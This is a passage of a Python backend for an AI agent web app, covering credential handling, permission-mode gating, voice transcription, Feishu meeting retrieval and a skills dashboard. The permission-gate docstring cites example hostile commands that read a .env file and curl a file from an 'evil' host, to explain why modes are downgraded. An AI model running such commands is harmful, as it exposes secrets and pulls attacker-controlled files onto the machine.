            f"budget_gateway_unavailable:{type(error).__name__}:{error}") from None


def _agent_instructions_subject(principal) -> str:
    return str((principal or {}).get("subject") or "").strip() or "local-owner"


def read_agent_instructions(principal) -> str:
    """读这个主体的 Agent 指令；读不到（库未配置等）按空处理，不打断聊天。"""
    from zale.work.agent_instructions import read_instructions

    try:
        with _docs_session() as session:
            return read_instructions(session, subject=_agent_instructions_subject(principal))
    except Exception:  # noqa: BLE001 — 指令是增强项，读失败不能让聊天 500
        return ""


def read_runtime_preference(principal) -> dict:
    """读这个主体的 Runtime 偏好（模型 / 思考强度）；读不到按「沿用宿主默认」处理。

    与 ``read_agent_instructions`` 同样的容错口径：Runtime 设置是增强项，
    库不可用时聊天必须照常跑（回落到 .env 的 MODEL）。
    """
    from zale.work.agent_runtime import read_preference

    try:
        with _docs_session() as session:
            return read_preference(session, subject=_agent_instructions_subject(principal))
    except Exception:  # noqa: BLE001 — 偏好读失败不能挡住对话
        return {"model": "", "effort": "", "base_url": ""}


def _byok_secret_refs(principal):
    """遍历这个主体的凭据，产出 provider=byok 的 SecretRef（跳过已撤销）。"""
    from zale.credentials import SecretRef
    from zale.work.agent_runtime import BYOK_PROVIDER

    store, error = _credential_store_or_error()
    if error:
        return
    subject = _agent_instructions_subject(principal)
    for row in store.list(subject=subject):
        if str(row.get("provider") or "") != BYOK_PROVIDER or row.get("revoked"):
            continue
        yield store, subject, SecretRef(
            secret_id=row["secret_id"], org_id=str(row.get("org_id") or ""),
            subject=subject, provider=BYOK_PROVIDER,
            revision=int(row.get("revision") or 1),
            allowed_actions=tuple(row.get("allowed_actions") or ()),
            allowed_targets=tuple(row.get("allowed_targets") or ()))


def read_byok_credential(principal):
    """返回 (secret_id, 明文密钥)；没配置返回 (None, None)。

    BYOK 的 API 密钥只进加密库（provider="byok"），不进 SystemState KV 表；
    取用走 ``store.use`` 的单次回调，明文不出这个函数。
    """
    from zale.credentials import SecretError

    for store, subject, ref in _byok_secret_refs(principal):
        try:
            value = store.use(ref, action="connect", adapter=lambda v, _t: v, subject=subject)
        except SecretError:
            continue
        if value:
            return ref.secret_id, value
    return None, None


def byok_state(principal) -> dict:
    """BYOK 的公开状态：端点、掩码、是否有密钥。永不含明文。"""
    preference = read_runtime_preference(principal)
    secret_id, value = read_byok_credential(principal)
    return {
        "base_url": str(preference.get("base_url") or ""),
        "model": str(preference.get("model") or ""),
        "configured": bool(preference.get("base_url")),
        "has_key": bool(value),
        "secret_id": secret_id or "",
        "key_hint": ("••••" + value[-4:]) if value else "",
    }


def _get_agent(session_id: str, permission_mode: str, api_base: str | None = None,
               api_key: str | None = None, model: str | None = None,
               auto_confirm_enabled: bool | None = None,
               secret_ref: str | None = None, principal=None,
               resolved_key: str | None = None) -> Agent:
    if resolved_key is not None:
        # Caller already resolved the credential (single decrypt per request).
        base = (api_base or "").strip() or API_BASE
        key = resolved_key or (api_key or "").strip() or (API_KEY if ALLOW_SERVER_KEY else None)
        name = (model or "").strip() or MODEL
        use_openai = not _is_anthropic_base(base)
    else:
        base, key, name, use_openai = _resolve_request_config(
            api_base, api_key, model, secret_ref=secret_ref, principal=principal)
    # 请求期按真实绑定地址修正后的自动批准开关（None → 用全局 AUTO_CONFIRM）
    allow_confirm = AUTO_CONFIRM if auto_confirm_enabled is None else auto_confirm_enabled
    # Agent 指令（Linger Agent Instructions）：进指纹，改了指令下一次请求就重建 Agent
    instructions = read_agent_instructions(principal)
    # 配置指纹：用户换 key/模型后，同会话的旧 Agent 不复用（上下文属于旧配置）
    fingerprint = _config_fingerprint(base, key, name) + (
        hashlib.sha256(instructions.encode("utf-8")).hexdigest(),)
    existing = AGENTS.get(session_id)
    if existing is not None and getattr(existing, "_web_config", None) == fingerprint:
        # 命中缓存也重绑：键不含 mode/auto_confirm，不重绑会把旧档位泄漏给本请求。
        _apply_web_permissions(existing, permission_mode, allow_confirm)
        _touch_session(session_id)
        return existing

    # 换凭据/模型：旧 Agent 必须关闭（降档会话上下文属于旧配置，保留只会泄漏），
    # 然后新建——"替换/淘汰关闭旧 Agent"（W07 验收）。
    if existing is not None:
        try:
            existing.abort()
        except Exception as error:  # noqa: BLE001
            # 换凭据时旧 agent 的 abort 失败，可能留下仍在跑的任务。
            print(f"[sessions] abort failed on credential switch for {session_id}: "
                  f"{type(error).__name__}: {error}")
        AGENTS.pop(session_id, None)

    agent = Agent(
        permission_mode=permission_mode,
        model=name,
        api_base=base if use_openai else None,
        anthropic_base_url=base if not use_openai else None,
        api_key=key,
        sdk_client=_web_sdk_client(base, key, name, use_openai),
        append_system_prompt=instructions,
    )
    # Web 会话 id 对齐落盘文件名，重启后可从 ~/.zale/sessions/<id>.json 恢复
    agent.session_id = session_id
    saved = load_session(session_id)
    if saved:
        agent.restore_session(saved)

    _apply_web_permissions(agent, permission_mode, allow_confirm)
    agent._web_config = fingerprint
    AGENTS[session_id] = agent
    _touch_session(session_id)
    return agent


class ChatRequest(BaseModel):
    session_id: str
    message: str
    permission_mode: str = "acceptEdits"
    # BYOK：用户自带的模型配置，优先于服务端 .env；不传则回落服务端
    api_base: str | None = None
    api_key: str | None = None
    model: str | None = None
    # EH-12：凭据引用。请求只携带引用，不携带明文；服务端从加密存储取出并
    # 只交给模型客户端。api_key 保留用于向后兼容（老客户端），但新客户端应改用本字段。
    api_secret_ref: str | None = None
    # EH-10：结构化引用。只有这里携带的 ID 才会被服务端按可信主体读取并注入；
    # message 正文里拼的 ID 只作展示，不作为读取依据。revision/sha256 用于版本绑定。
    document_refs: list[object] = []
    attachment_refs: list[object] = []


# permission_mode 白名单：只接受已知档；非法值（如 'plan '、'Default'、'foo'）回退到最安全的
# 'default'，避免未知档在 check_permission 里匹配不到任何分支而被静默当作放行。
PERMISSION_MODES = {"default", "plan", "acceptEdits", "bypassPermissions", "dontAsk"}


def _safe_permission_mode(mode: str | None) -> str:
    m = mode or ""
    return m if m in PERMISSION_MODES else "default"


def _gate_permission_mode(mode: str, auto_confirm: bool, exposed_bind: bool = False) -> str:
    """服务端安全门：不会自动批准时，禁止客户端使用危险的自动放行档。

    bypassPermissions 会在 check_permission 里短路一切确认（含「非自动批准 → 拒绝」
    的安全默认）；在 0.0.0.0 等对外部署上，客户端发该档即可无条件跑 shell / 写文件。
    本地部署下降级为 default（run_shell 等仍需确认，将被拒绝）；对外绑定下与 acceptEdits
    一致降级为 dontAsk —— default 档仍会无确认放行「工作区内既有文件」的写
    （write_file/edit_file 指向已存在路径时不触发 confirm），对外等于留下裸写盘口子。

    acceptEdits（ChatRequest 默认档）只对「对外绑定 + 未自动批准」降级：该组合下客户端
    发 acceptEdits 会让非黑名单 shell（如 `powershell -Command Get-Content .env`、
    `curl http://evil/x -o f`）跳过确认直接执行，也可无确认写工作区文件，与 bypass 同样
    危险。降级为 dontAsk（EDIT_TOOLS 写盘 + shell 一律 deny）。本地回环 + 显式关闭自动
    批准的裸跑不受影响（保持 acceptEdits）。
    """
    if not auto_confirm:
        if mode == "bypassPermissions":
            # 对外绑定与 acceptEdits 一致降级到 dontAsk（default 终点仍留有既有文件裸写口子）；
            # 本地回环保持原降级终点 default。
            return "dontAsk" if exposed_bind else "default"
        if mode == "acceptEdits" and exposed_bind:
            # 降级目标取 dontAsk 而非 default：default 档虽拦截非黑名单 shell（走确认 → 被拒），
            # 但仍无确认放行「工作区内既有文件」的写（write_file/edit_file 指向已存在路径时
            # 不触发 confirm），对外部署下等于留下裸写盘口子；dontAsk 才能真正禁掉编辑写盘。
            return "dontAsk"
        if mode == "default" and exposed_bind:
            # Exposed bind + no auto-confirm: an explicit "default" (or an invalid
            # value that _safe_permission_mode falls back to "default") hits the same
            # hole -- default mode leaves write_file/edit_file to existing workspace
            # paths unconfirmed (see tools.check_permission), i.e. an unconfirmed
            # write-through. Downgrade default to dontAsk here (edit writes and
            # non-allowlisted shell are denied). Local loopback is unaffected.
            return "dontAsk"
    return mode


class StopRequest(BaseModel):
    session_id: str


# ---------------------------------------------------------------------------
# Skills 观测台：只读聚合 .zale/skill-evolution/ 审计产物，不重写核心逻辑
# ---------------------------------------------------------------------------

EVOLUTION_DIR = state_root(ROOT) / "skill-evolution"
ONLINE_EVAL_DIR = EVOLUTION_DIR / "online-eval"

# 六门槛中文名（顺序：证据量三项 + 质量三项）
GATE_META = [
    # 评测语义 v2：第一门槛为成绩组（使用窗口）样本，非全部回放样本
    ("score", "成绩组样本", "count", "min_score_samples"),
    ("promotion", "晋级集样本", "count", "min_promotion_tests"),
    ("retrieved", "检索判断", "count", "min_retrieved"),
    ("used_rate", "使用率", "rate", "min_used_rate"),
    ("relevance_rate", "相关率", "rate", "min_relevance_rate"),
    ("rule_pass", "规则通过率", "rate", "min_rule_pass_rate"),
]


def _read_json_file(path: Path):
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except Exception:  # noqa: BLE001
        return None


def _read_jsonl_file(path: Path) -> list[dict]:
    """读 JSONL；坏行与整文件失败不再静默，而是记入 last_jsonl_errors。

    旧实现两层静默：坏行跳过、整文件异常返回空列表。前端看到的是"没有数据"，
    无法区分"真的没有"与"文件坏了/权限不够"。
    """
    global last_jsonl_errors
    rows: list[dict] = []
    last_jsonl_errors = []
    try:
        text = path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError) as error:
        last_jsonl_errors.append({"file": path.name, "kind": "read-failed",
                                  "reason": f"{type(error).__name__}: {error}"[:160]})
        return rows
    for index, line in enumerate(text.splitlines(), start=1):
        line = line.strip()
        if not line:
            continue
        try:
            rows.append(json.loads(line))
        except ValueError as error:
            last_jsonl_errors.append({"file": path.name, "kind": "bad-line", "line": index,
                                      "reason": str(error)[:120]})
    return rows


# 最近一次 JSONL 读取跳过/失败的原因（供接口把"文件坏了"与"没有数据"分开）。
last_jsonl_errors: list[dict] = []


def _display_messages(openai_messages: list | None, anthropic_messages: list | None) -> list[dict]:
    """从两种协议的消息历史里提取可展示对话（过滤系统/工具/注入内容）。"""
    out: list[dict] = []
    if openai_messages:
        for m in openai_messages:
            role = m.get("role")
            content = m.get("content")
            if role in ("user", "assistant") and isinstance(content, str) and content.strip():
                # 剥离检索注入的 skills 上下文块（非用户真实输入）
                text = content.split("<retrieved_skills>")[0].rstrip()
                if text.strip():
                    out.append({"role": role, "text": text[:20000]})
    elif anthropic_messages:
        for m in anthropic_messages:
            role = m.get("role")
            content = m.get("content")
            if role == "user" and isinstance(content, str) and content.strip():
                text = content.split("<retrieved_skills>")[0].rstrip()
                if text.strip():
                    out.append({"role": "user", "text": text[:20000]})
            elif role == "assistant" and isinstance(content, list):
                text = "".join(
                    str(b.get("text") or "")
                    for b in content
                    if isinstance(b, dict) and b.get("type") == "text"
                ).strip()
                if text:
                    out.append({"role": "assistant", "text": text[:20000]})
    return out


@app.get("/api/history")
async def history(session_id: str):
    """会话历史：优先读内存 Agent；服务重启后从落盘文件恢复展示。"""
    _reject_unsafe_session_id(session_id)
    agent = AGENTS.get(session_id)
    if agent is not None:
        if agent.use_openai:
            return {"messages": _display_messages(agent._openai_messages, None)}
        return {"messages": _display_messages(None, agent._anthropic_messages)}
    saved = load_session(session_id)
    if saved:
        return {"messages": _display_messages(saved.get("openaiMessages"), saved.get("anthropicMessages"))}
    return {"messages": []}


_FEISHU_APPLY_RE = re.compile(r"https://open\.feishu\.cn/app/[^\s\"']+/auth\?[^\s\"']+")


def _feishu_error_payload(resp, default_hint: str = "") -> dict:
    """把飞书拒绝变成可操作的结果：错误码 + 原文 + 权限申请链接。

    飞书在缺权限时把申请链接写进 message 里（99991672）。前端要能直接点，
    所以单独抽成 applyUrl，而不是让用户从一段报错里自己抠。
    """
    message = str(getattr(resp, "msg", "") or "")
    match = _FEISHU_APPLY_RE.search(message)
    payload = {
        "ok": False,
        "error": "feishu_api_error",
        "code": getattr(resp, "code", None),
        "message": message or "飞书接口拒绝",
    }
    if match:
        payload["applyUrl"] = match.group(0)
        payload["requiredScopes"] = _feishu_scopes(message)
        payload["hint"] = "应用还没开通这些权限。点「去开通权限」申请，管理员审核后即可拉到会议。"
    elif default_hint:
        payload["hint"] = default_hint
    return payload


def _feishu_scopes(message: str) -> list[str]:
    """从 'One of the following scopes is required: [a, b]' 里取出 scope 列表。"""
    match = re.search(r"scopes? is required:\s*\[([^\]]+)\]", message)
    if not match:
        return []
    return [part.strip() for part in match.group(1).split(",") if part.strip()]


# ═══════════ 语音输入（ASR）═══════════
# Linger 的 voice-mode 是 ASR → 实时草稿 → 可编辑 → 发送。这里只做 ASR：
# 返回文本，前端填进输入框由用户改完再发。不自动发送、不静默改用户输入。
_VOICE_DIR = state_root(Path.home()) / "voice"
_WHISPER_MODEL = None
_WHISPER_LOCK = None


class VoiceRequest(BaseModel):
    # 前端 MediaRecorder 录出来的音频（base64），格式随浏览器
    audio_base64: str = ""
    format: str = "webm"
    # 可选：飞书 ASR（需要 file_id，当前应用缺权限）
    provider: str = "local"
    language: str = "zh"


def _voice_decode_audio(raw: bytes, fmt: str) -> Path:
    """把上传的音频落到临时文件；非 wav 交给 ffmpeg 转 16k 单声道 wav。"""
    import subprocess
    _VOICE_DIR.mkdir(parents=True, exist_ok=True)
    stem = f"in-{secrets.token_hex(6)}"
    src = _VOICE_DIR / f"{stem}.{fmt or 'webm'}"
    src.write_bytes(raw)
    # 输出必须与输入不同名：ffmpeg 拒绝同源同目标（wav 输入时 with_suffix 会撞车）。
    wav = _VOICE_DIR / f"{stem}.16k.wav"
    try:
        subprocess.run(
            ["ffmpeg", "-y", "-loglevel", "error", "-i", str(src),
             "-ar", "16000", "-ac", "1", str(wav)],
            check=True, capture_output=True, timeout=120)
    except FileNotFoundError:
        raise RuntimeError("ffmpeg_not_found") from None
    except subprocess.CalledProcessError as error:
        detail = (error.stderr or b"").decode("utf-8", "replace")[:300]
        raise RuntimeError(f"ffmpeg_decode_failed: {detail}") from None
    finally:
        # Cleanup path: the source is already consumed, so a failed unlink must
        # not mask a successful decode. missing_ok keeps this free of a bare pass.
        src.unlink(missing_ok=True)
    return wav


async def _voice_whisper(wav: Path, language: str) -> dict:
    """本地 Whisper 转写。模型首次加载后常驻，避免每次请求重新读盘。"""
    global _WHISPER_MODEL, _WHISPER_LOCK
    if _WHISPER_LOCK is None:
        _WHISPER_LOCK = asyncio.Lock()
    import whisper  # 延迟导入：没装 whisper 的服务仍能启动
    async with _WHISPER_LOCK:
        if _WHISPER_MODEL is None:
            # base 已在 ~/.cache/whisper 里；没有缓存时 whisper 会自己下载
            _WHISPER_MODEL = whisper.load_model("base")
        model = _WHISPER_MODEL
    # 推理是 CPU 密集的：放线程池，别阻塞事件循环
    return await asyncio.get_running_loop().run_in_executor(
        None, lambda: model.transcribe(str(wav), language=language or None, fp16=False))


@app.post("/api/voice/transcribe")
async def voice_transcribe(req: VoiceRequest):
    """把一段录音转成文字（Linger voice-mode 的 ASR 段）。"""
    if not (req.audio_base64 or "").strip():
        return {"ok": False, "error": "empty_audio",
                "message": "没有收到音频数据。"}
    try:
        import base64
        raw = base64.b64decode(req.audio_base64, validate=False)
    except Exception:  # noqa: BLE001
        return {"ok": False, "error": "bad_base64",
                "message": "音频不是合法的 base64。"}
    if len(raw) > 25 * 1024 * 1024:
        return {"ok": False, "error": "audio_too_large",
                "message": "单段录音上限 25MB（约 10 分钟）。"}
    return await transcribe_audio(raw, req.format, req.language, req.provider or "local")


# ── 语音转写后端（Linger 的语音要配 Soniox / xAI 密钥才可用；这里对应两种来源）──
#   ZALE_ASR_URL          OpenAI 兼容转写接口的完整地址（…/audio/transcriptions）
#   ZALE_ASR_MODEL        模型名，默认 whisper-1
#   ZALE_ASR_API_KEY      密钥，缺省复用 API_KEY
# 都没配时回落本机 Whisper（需要 whisper + ffmpeg）。
_ASR_URL = _clean(env_get("ZALE_ASR_URL"))
_ASR_MODEL = _clean(env_get("ZALE_ASR_MODEL")) or "whisper-1"
_ASR_KEY = _clean(env_get("ZALE_ASR_API_KEY")) or API_KEY


def _local_asr_available() -> bool:
    import importlib.util
    import shutil

    try:
        return importlib.util.find_spec("whisper") is not None and shutil.which("ffmpeg") is not None
    except (ImportError, ValueError):
        return False


_ASR_BACKEND = "remote" if _ASR_URL else ("local" if _local_asr_available() else "")


def _transcribe_remote(raw: bytes, fmt: str, language: str) -> dict:
    """把录音以 multipart 交给 OpenAI 兼容的转写接口，取回 {"text": ...}。"""
    import mimetypes
    import urllib.error
    import urllib.request

    ext = fmt if fmt in {"wav", "m4a", "ogg", "mp3", "webm"} else "webm"
    boundary = "----zale" + os.urandom(8).hex()
    head = (f'--{boundary}\r\nContent-Disposition: form-data; name="model"\r\n\r\n{_ASR_MODEL}\r\n').encode()
    if language:
        head += (f'--{boundary}\r\nContent-Disposition: form-data; name="language"\r\n\r\n{language}\r\n').encode()
    head += (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="audio.{ext}"\r\n'
             f"Content-Type: {mimetypes.guess_type('audio.' + ext)[0] or 'application/octet-stream'}\r\n\r\n").encode()
    body = head + raw + f"\r\n--{boundary}--\r\n".encode()
    request = urllib.request.Request(_ASR_URL, data=body, method="POST", headers={
        "Authorization": "Bearer " + _ASR_KEY,
        "Content-Type": "multipart/form-data; boundary=" + boundary})
    try:
        with urllib.request.urlopen(request, timeout=120) as response:
            payload = json.loads(response.read(1 << 20).decode("utf-8", "replace"))
    except urllib.error.HTTPError as error:
        # 服务商的错误正文可能回显请求内容，这里只报状态码
        error.read(1)
        return {"ok": False, "error": "transcribe_provider_rejected",
                "message": f"转写服务返回 {error.code}", "data": None}
    except (urllib.error.URLError, OSError, ValueError) as error:
        return {"ok": False, "error": "transcribe_provider_unreachable",
                "message": f"转写服务不可达：{error}", "data": None}
    text = str((payload.get("text") if isinstance(payload, dict) else "") or "").strip()
    return {"ok": True, "data": {"text": text, "provider": "openai-compatible",
                                 "language": language, "segments": []}}


async def transcribe_audio(raw: bytes, fmt: str = "", language: str = "", provider: str = "local") -> dict:
    """录音字节 → 文字：配置了转写服务就转发给服务商，否则走本机 Whisper。"""
    if _ASR_BACKEND == "remote":
        return await asyncio.get_running_loop().run_in_executor(
            None, _transcribe_remote, raw, (fmt or "").strip().lower(), (language or "").strip())
    if provider == "feishu":
        return await _voice_feishu(raw, fmt)

    wav = None
    try:
        wav = _voice_decode_audio(raw, fmt)
    except RuntimeError as error:
        reason = str(error)
        message = ("服务端找不到 ffmpeg，无法解码浏览器录音。"
                   "把 ffmpeg 放进 PATH 后重试。") if reason == "ffmpeg_not_found" else (
                   "音频解码失败：" + reason)
        return {"ok": False, "error": reason.split(":")[0], "message": message}

    try:
        result = await _voice_whisper(wav, language)
        text = str(result.get("text") or "").strip()
        return {"ok": True, "data": {
            "text": text,
            "provider": "whisper-base",
            "language": result.get("language") or language,
            # Linger 的语音草稿保留分段，用户可逐段改
            "segments": [
                {"start": round(float(seg.get("start") or 0), 2),
                 "end": round(float(seg.get("end") or 0), 2),
                 "text": str(seg.get("text") or "").strip()}
                for seg in (result.get("segments") or [])
            ],
        }}
    except ImportError:
        return {"ok": False, "error": "whisper_not_installed",
                "message": "服务端没装 whisper：pip install openai-whisper 后重启。"}
    except Exception as error:  # noqa: BLE001
        return {"ok": False, "error": "transcribe_failed",
                "message": f"{type(error).__name__}: {error}"}
    finally:
        if wav is not None:
            wav.unlink(missing_ok=True)


async def _voice_feishu(raw: bytes, fmt: str) -> dict:
    """飞书 ASR 后端：需要先上传文件拿 file_id，且应用要有 speech_to_text 权限。

    当前机器人缺该权限，所以这里如实返回缺口而不是假装成功。
    """
    return {"ok": False, "error": "feishu_asr_unavailable",
            "message": "飞书语音转写需要先上传文件拿到 file_id 并开通 "
                       "speech_to_text 权限；本机默认走本地 Whisper。"}


@app.get("/api/meetings")
async def meetings(days: int = 7, meeting_id: int = 0):
    """飞书会议：列表 / 单场录制与纪要。

    用户明确要求「靠接入飞书会议来实现」，不自建语音会议。这里只做读取：
    会议列表、该场的录制文件与纪要入口。拉不到就如实报原因（权限未开、
    企业未开通、凭据缺失），不假装空列表。

    ``lark_oapi`` 是同步阻塞的 SDK（实测一次列表请求 18 秒），在 async 端点里
    直接调用会把整个事件循环堵住：同进程的其它请求（含资料库「会议」页签之外
    的并发请求）全部排队。因此这里统一下沉到线程池执行。
    """
    return await asyncio.get_running_loop().run_in_executor(
        None, _meetings_sync, int(days or 7), int(meeting_id or 0))


_MEETINGS_CACHE_TTL_SECONDS = 60.0
_meetings_cache: dict[tuple[int, int], tuple[float, dict]] = {}
_meetings_cache_lock = threading.Lock()


def _meetings_sync(days: int = 7, meeting_id: int = 0) -> dict:
    """``/api/meetings`` 的同步实现（只在线程池里跑）。

    飞书 vc 列表是慢接口（冷启动一次可到十几秒），而资料库「会议」页签、
    侧栏会议组、会议录音窗口都会读它。加 60 秒 TTL 缓存，避免切一次页签
    就重新打一次飞书；失败结果不缓存，下次仍会重试。
    """
    key = (int(days or 7), int(meeting_id or 0))
    now_ts = time.time()
    with _meetings_cache_lock:
        hit = _meetings_cache.get(key)
    if hit and now_ts - hit[0] < _MEETINGS_CACHE_TTL_SECONDS:
        return hit[1]
    payload = _meetings_fetch(days, meeting_id)
    if payload.get("ok"):
        with _meetings_cache_lock:
            _meetings_cache[key] = (now_ts, payload)
    return payload


def _normalize_meeting(item) -> dict:
    """把飞书 ``MeetingInfo`` 压成前端要用的稳定形状。

    飞书 vc 的字段名是 ``meeting_id`` / ``meeting_topic`` / ``meeting_start_time``
    （Unix 秒的**字符串**）/ ``number_of_participants``，而资料库「会议」页签按
    Linger 的日历+列表渲染，需要 ``topic`` / ``start_time``（整数秒）/
    ``participant_count``。以前前端直接读 ``m.topic`` 与 ``m.start_time``，
    真拿到会议时只会显示「未命名会议」和「—」—— 这里做一次显式归一，
    原始字段仍然保留，避免丢信息。
    """
    def pick(name: str, *fallbacks):
        for key in (name, *fallbacks):
            value = getattr(item, key, None)
            if value not in (None, ""):
                return value
        return None

    def as_int(value):
        try:
            return int(float(value))
        except (TypeError, ValueError):
            return None

    start = as_int(pick("meeting_start_time", "start_time"))
    end = as_int(pick("meeting_end_time", "end_time"))
    payload = _jsonable(item)
    if not isinstance(payload, dict):
        payload = {"raw": payload}
    payload.update({
        "meeting_id": pick("meeting_id", "id"),
        "topic": pick("meeting_topic", "topic"),
        "start_time": start,
        "end_time": end,
        "participant_count": as_int(
            pick("number_of_participants", "participant_count")),
        "organizer": pick("organizer", "host_user"),
        "recording": bool(getattr(item, "recording", False)),
    })
    return payload


def _meetings_fetch(days: int = 7, meeting_id: int = 0) -> dict:
    """真正打飞书 vc 接口的那一层。"""
    cfg = _feishu_config()
    if not (cfg["app_id"] and cfg["app_secret"]):
        return {"ok": False, "error": "feishu_credentials_missing",
                "message": "飞书机器人凭据未配置，先在 feishu-daily-agent/.env 里填上。"}
    try:
        import lark_oapi as lark
        from lark_oapi.api.vc.v1 import (
            GetMeetingListRequest,
            GetMeetingRecordingRequest,
        )
    except ImportError:
        return {"ok": False, "error": "lark_sdk_missing",
                "message": "缺少 lark_oapi：pip install lark-oapi 后重启服务。"}

    client = (lark.Client.builder()
              .app_id(cfg["app_id"])
              .app_secret(cfg["app_secret"])
              .log_level(lark.LogLevel.WARNING)
              .build())

    if meeting_id:
        try:
            req = (GetMeetingRecordingRequest.builder()
                   .meeting_id(meeting_id).build())
            resp = client.vc.v1.meeting_recording.get(req)
            if not resp.success():
                return _feishu_error_payload(resp, "读取录制失败")
            return {"ok": True, "data": _jsonable(resp.data)}
        except Exception as error:  # noqa: BLE001
            return {"ok": False, "error": "feishu_call_failed",
                    "message": f"{type(error).__name__}: {error}"}

    days = max(1, min(int(days or 7), 365))
    now = int(time.time())
    try:
        req = (GetMeetingListRequest.builder()
               .start_time(now - days * 86400)
               .end_time(now)
               .page_size(50)
               .build())
        resp = client.vc.v1.meeting_list.get(req)
        if not resp.success():
            return _feishu_error_payload(
                resp, "确认应用已开通 vc:meeting:readonly 并由管理员审核。")
        raw = getattr(resp.data, "meeting_list", None) or []
        items = [_normalize_meeting(item) for item in raw]
        return {"ok": True, "data": {"days": days, "meetings": items}}
    except Exception as error:  # noqa: BLE001
        return {"ok": False, "error": "feishu_call_failed",
                "message": f"{type(error).__name__}: {error}"}


@app.get("/api/activity")
async def activity(request: Request, session_id: str, message_id: str = ""):
    """右侧栏「活动」面板的数据源：按轮次返回执行链。

    - 不传 message_id：返回该会话全部轮次（最新的在前），供 agentActivity 面板
      显示「这个会话里 Agent 最近在跑什么」。
    - 传 message_id：只返回那一轮（taskActivity 面板：某条消息触发的执行链）。

    归属校验：写入时记录了可信主体（见 ``_activity_append``）。读取时同一主体
    放行，其他主体（含另一个管理员）一律 403 ``activity_not_authorized``，响应
    只含机器可读原因码、不含任何提示文本或执行链内容。
    """
    _reject_unsafe_session_id(session_id)
    data = _activity_read(session_id)
    denied = _activity_denial(request, data)
    if denied:
        return JSONResponse(status_code=403, content=denied)
    turns = [t for t in data.get("turns", []) if isinstance(t, dict)]
    if message_id:
        turns = [t for t in turns if t.get("id") == message_id]
    turns.sort(key=lambda t: str(t.get("startedAt") or ""), reverse=True)
    running = bool(RUNNING.get(session_id))
    return {"ok": True, "data": {"running": running, "turns": turns}}


@app.get("/api/skills")
async def skills_overview():
    def _skill_search_summary(name: str) -> dict:
        """DE-36 搜索增强状态摘要（eval/skill_search_eval 与 CLI 同一函数）。"""
        try:
            from eval.skill_search_eval import skill_search_summary

            return skill_search_summary(name)
        except Exception:
            return {"found": False}

    report = _read_json_file(EVOLUTION_DIR / "online_eval_report.json") or {}
    usage_stats = _read_json_file(EVOLUTION_DIR / "skill_usage_stats.json") or {}
    champions = (_read_json_file(ONLINE_EVAL_DIR / "champions.json") or {}).get("champions", {})
    events = _read_jsonl_file(EVOLUTION_DIR / "usage.jsonl")

    raw_thresholds = report.get("thresholds") or {}
    # v2 字段名 min_score_samples；旧报告用 min_replay_samples（语义已改为成绩组样本）
    thresholds = {
        "min_score_samples": int(raw_thresholds.get("min_score_samples")
                                 or raw_thresholds.get("min_replay_samples") or 3),
        "min_promotion_tests": int(raw_thresholds.get("min_promotion_tests") or 1),
        "min_retrieved": int(raw_thresholds.get("min_retrieved") or 5),
        "min_used_rate": float(raw_thresholds.get("min_used_rate") or 0.2),
        "min_relevance_rate": float(raw_thresholds.get("min_relevance_rate") or 0.35),
        "min_rule_pass_rate": float(raw_thresholds.get("min_rule_pass_rate") or 0.8),
    }

    skills_out: list[dict] = []
    for item in report.get("skills", []):
        name = str(item.get("skill") or "")
        usage = usage_stats.get(name, {}) if isinstance(usage_stats, dict) else {}
        replay = item.get("replay") or {}
        ev = item.get("eval") or {}
        # 评测语义 v2：成绩组（使用窗口）样本 = replay.count - evidence 组；
        # 旧报告无分组字段时全部样本都是证据组（决策窗口出身），成绩组为 0
        evidence_count = int(replay.get("evidence", 0) or 0)
        score_count = max(0, int(replay.get("count", 0) or 0) - evidence_count)
        current = {
            "score": score_count,
            "promotion": int(replay.get("promotion_test", 0) or 0),
            "retrieved": int(item.get("retrieved", 0) or 0),
            "used_rate": float(item.get("used_rate", 0.0) or 0.0),
            "relevance_rate": float(item.get("relevance_rate", 0.0) or 0.0),
            "rule_pass": float(ev.get("pass_rate", 0.0) or 0.0),
        }
        gates = []
        for key, label, kind, threshold_key in GATE_META:
            required = thresholds.get(threshold_key, 0)
            gates.append({
                "key": key, "label": label, "kind": kind,
                "current": current[key], "required": required,
                "ok": current[key] >= float(required),
            })
        # 检索权重（与核心运行时约定一致：healthy ×1.25 / watch ×0.75，孵化期不动）
        status = str(item.get("status") or "")
        weight = 1.0
        if status == "healthy":
            weight = 1.25
        elif status == "watch":
            weight = 0.75
        skills_out.append({
            "skill": name,
            "status": status,
            "reasons": item.get("reasons", []),
            "lineage_id": item.get("lineage_id", ""),
            "current_version": item.get("current_version", ""),
            "source": usage.get("source", ""),
            "last_action": item.get("last_action", ""),
            "last_time": item.get("last_time", ""),
            "counts": {
                "retrieved": int(item.get("retrieved", 0) or 0),
                "relevant": int(item.get("relevant", 0) or 0),
                "used": int(item.get("used", 0) or 0),
                "created": int(item.get("created", 0) or 0),
                "evolutions": int(item.get("evolutions", 0) or 0),
                "invocations": int(item.get("invocations", 0) or 0),
                "feedback": int(item.get("feedback", 0) or 0),
            },
            "rates": {
                "used_rate": current["used_rate"],
                "relevance_rate": current["relevance_rate"],
                "used_when_relevant_rate": float(item.get("used_when_relevant_rate", 0.0) or 0.0),
            },
            "replay": {
                "count": int(replay.get("count", 0) or 0),
                # v2 双组：evidence=决策窗口样本（只诊断，不进门槛）；score=成绩组
                "evidence": evidence_count,
                "score": score_count,
                "mutate_dev": int(replay.get("mutate_dev", 0) or 0),
                "promotion_test": current["promotion"],
                "sources": replay.get("sources", []),
            },
            "eval": {
                "total_score": float(ev.get("total_score", 0.0) or 0.0),
                "average_score": float(ev.get("average_score", 0.0) or 0.0),
                "pass_rate": current["rule_pass"],
                "hard_failures": int(ev.get("hard_failures", 0) or 0),
                "promotion_test_pass_rate": float(ev.get("promotion_test_pass_rate", 0.0) or 0.0),
                "by_rule": ev.get("by_rule", []),
            },
            "candidate_eval": {
                "candidate_count": int((item.get("candidate_eval") or {}).get("candidate_count", 0) or 0),
                "best_candidate": (item.get("candidate_eval") or {}).get("best_candidate", {}),
                "has_promotion_test_eval": bool((item.get("candidate_eval") or {}).get("has_promotion_test_eval")),
            },
            "gates": gates,
            "retrieval_weight": weight,
            "champion": champions.get(str(item.get("lineage_id") or "")),
            "last_reason": usage.get("last_reason", ""),
            "last_score": float(usage.get("last_score", 0.0) or 0.0),
            # DE-36：Skill 详情接搜索状态（同一 search ID 与证据；详情走 /api/skills/search）
            "search": _skill_search_summary(name),
        })

    events_out = [
        {
            "skill": str(e.get("skill") or ""),
